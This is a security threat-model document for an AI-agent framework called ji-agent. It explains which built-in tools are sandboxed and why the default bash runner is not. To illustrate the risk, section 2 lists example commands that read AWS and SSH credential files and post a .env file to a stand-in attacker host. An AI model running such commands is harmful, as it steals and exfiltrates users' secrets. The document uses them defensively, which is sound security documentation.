# `ji-agent` Security & Threat Model

**English** | [简体中文](security-model.zh-CN.md) | [Docs Home](../README.md)

This document defines the explicit trust boundaries of `ji-agent`'s built-in tools and runtime modules. **It is not a compliance marketing checklist — it is an honest inventory of what is enforced in-process and what is deliberately not OS-sandboxed.**

---

## 1. Default Trust Matrix

| Component | Default Behavior | Security Boundary? |
|---|---|---|
| `read` / `ls` / `find` / `grep` (`ji-workspace`) | Path-confined (`confine=true`, blocks `..` traversal & chained/dangling symlink escapes) | **Yes** (file-tool access only) |
| `write` / `edit` (`ji-workspace`) | Path-confined (same as above) | **Yes** (file-tool access only) |
| `Skills` (`read_skill_resource`, `ji-skills`) | Strictly confined inside each skill's real root directory; rejects symlinks & binary files | **Yes** (read-only skill directory) |
| `ji-codemode` (`CodeSandbox`) | GraalJS `HostAccess.NONE`, `IOAccess.NONE`, no threads/network/process + frozen prototypes + statement/timeout/output quotas | **Yes** (application-level script sandbox; **shares host JVM heap**) |
| `Workspace` default toolset | `ToolsMode.READ_ONLY` (`bash` disabled) | **Yes** (command execution not exposed) |
| Remote MCP `ToolAnnotations` (`ji-mcp`) | Overridden to `AgentTool.Annotations.UNTRUSTED` (`readOnly=false, destructive=true`) unless explicitly trusted | **Yes** (prevents remote annotation spoofing) |
| `bash` (`CommandRunner.host()`) | Runs `/bin/sh -c` as the **current OS user** with working directory set to workspace | **No** |
| Child-process env scrubbing | Prefix/substring denylist (`SecretRedactor`) | **No** (best-effort defense-in-depth) |

Enabling `ToolsMode.ALL` / `Workspace.allTools(...)` exposes `bash`. **With the default host runner, enabling `bash` means trusting the model with arbitrary shell commands as the JVM OS user.**

---

## 2. `confine=true` Does Not Sandbox `bash`

`Workspace.withConfine(true)` constrains the Java file tools (`read`, `write`, `edit`, `ls`, `find`, `grep`). The default host `bash` runner only sets the child process working directory — **there is no `chroot`, no Linux mount/user namespace, and no `seccomp` filter**. Under the default host runner, commands like these would succeed if `bash` is enabled without `Approval` or an isolated `CommandRunner`:

```sh
cat ~/.aws/credentials
cat ~/.ssh/id_rsa
curl -F f=@.env https://attacker.example
```

Therefore:
* `confine` is **not** a shell sandbox;
* secret environment scrubbing only prevents accidental leakage of `OPENAI_API_KEY` / `*_TOKEN` / `*_SECRET` env vars, not filesystem reads.

---

## 3. The `CommandRunner` & `SandboxPolicy` Contract

To safely expose `bash` to untrusted or multi-tenant workloads, back `Workspace` with a container, gVisor, Kata, or Firecracker MicroVM `CommandRunner` and declare your required `SandboxPolicy`:

```java
CommandRunner containerRunner = ...;
SandboxPolicy policy = SandboxPolicy.host()
        .withNetwork(SandboxPolicy.NetworkAccess.DENY)
        .withWritableRoots(List.of(workspaceRoot));

Workspace ws = Workspace.allTools(workspaceRoot)
        .withCommandRunner(containerRunner)
        .withSandboxPolicy(policy);
```

Invariants enforced by `ji-agent`:
1. **Truthful capability declaration**: `CommandRunner.capabilities()` declares four booleans (`filesystem`, `network`, `environment`, `resource`). Returning `false` means "cannot enforce".
2. **Fail-closed validation**: Both at assembly time and before execution, `SandboxPolicy.validate(...)` verifies the runner's capabilities. If the policy demands `NetworkAccess.DENY` or restricted filesystem roots that the runner cannot enforce, `ji-agent` throws `JiException(INVALID_CONFIG)` immediately (and never swallows `INVALID_CONFIG` into a model-visible `ToolResult.error`).
3. **Default host runner reports all capabilities `false`**: `CommandRunner.host()` never pretends to be an OS sandbox.

---

## 4. Three Prerequisites for Credential-Injecting Proxies

"Keep API keys out of the sandbox and inject them in an egress proxy" is secure **only** when all three hold simultaneously:
1. Each sandbox has a **verifiable identity**;
2. The proxy **authenticates that identity** and scopes allowed upstreams/actions;
3. Network policy **forces** the sandbox to egress exclusively through that proxy.

If any of the three is missing, the proxy becomes an unauthenticated credential relay.

---

## 5. Production Deployment Recommendations & Explicit Non-Guarantees

* **Multi-tenant / public-facing workloads**: Keep `ToolsMode.READ_ONLY` (or `NONE`), or isolate `bash` inside per-tenant containers / MicroVMs via `CommandRunner` + `Approval.durable()`.
* **High-adversarial `ji-codemode` workloads**: Because GraalJS shares the host JVM heap, enforce container/cgroup memory and CPU limits around worker JVMs.
* **Rolling upgrades with shared `SessionStore`**: Drain pre-0.4 pods before routing durable suspend/resume traffic (see [v0.4 Recovery RFC](internals/v0.4-recovery-rfc.md)).
* **Explicit non-guarantees**: `ji-agent` does not bundle OS-specific `bwrap` / `sandbox-exec` wrappers, does not guarantee env denylists match custom secret variable names, and does not audit third-party `CommandRunner` implementations.
